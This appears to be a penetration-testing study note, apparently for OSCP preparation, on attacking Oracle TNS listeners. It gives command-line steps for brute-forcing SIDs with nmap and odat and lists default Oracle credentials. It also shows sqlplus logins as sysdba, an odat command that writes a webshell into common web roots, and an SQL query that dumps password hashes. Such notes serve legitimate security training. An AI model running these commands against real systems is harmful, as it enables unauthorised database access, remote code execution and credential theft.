# Oracle TNS Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | SID bruteforce | nothing | valid SID |
| 2 | Default credentials | valid SID | DB access |
| 3 | File upload → webshell | valid creds + web root | code execution |
| 4 | Hash extraction | valid creds | password hashes |

## 1. SID bruteforce

```shell
nmap <ip> -p 1521 -sV --open --script oracle-sid-brute
odat.py sidguesser -s <ip>
```

## 2. Default credentials

```text
Oracle 9:      CHANGE_ON_INSTALL
DBSNMP:        dbsnmp
scott:         tiger
system:        manager
```

```shell
sqlplus <user>/<pass>@<ip>/<SID>
sqlplus <user>/<pass>@<ip>/<SID> as sysdba
```

## 3. File upload → webshell

`odat` can write files through `utlfile` when the account has the right privileges.

```shell
odat.py utlfile -s <ip> -d <SID> -U <user> -P <pass> --sysdba --putFile <webroot> <output> ./<payload>
```

```text
Linux:   /var/www/html
Windows: C:\inetpub\wwwroot
```

## 4. Hash extraction

```sql
select name, password from sys.user$;
```

> Hashes can be cracked offline or reused.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/1521 Oracle TNS/Oracle TNS|Oracle TNS]] — main note
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
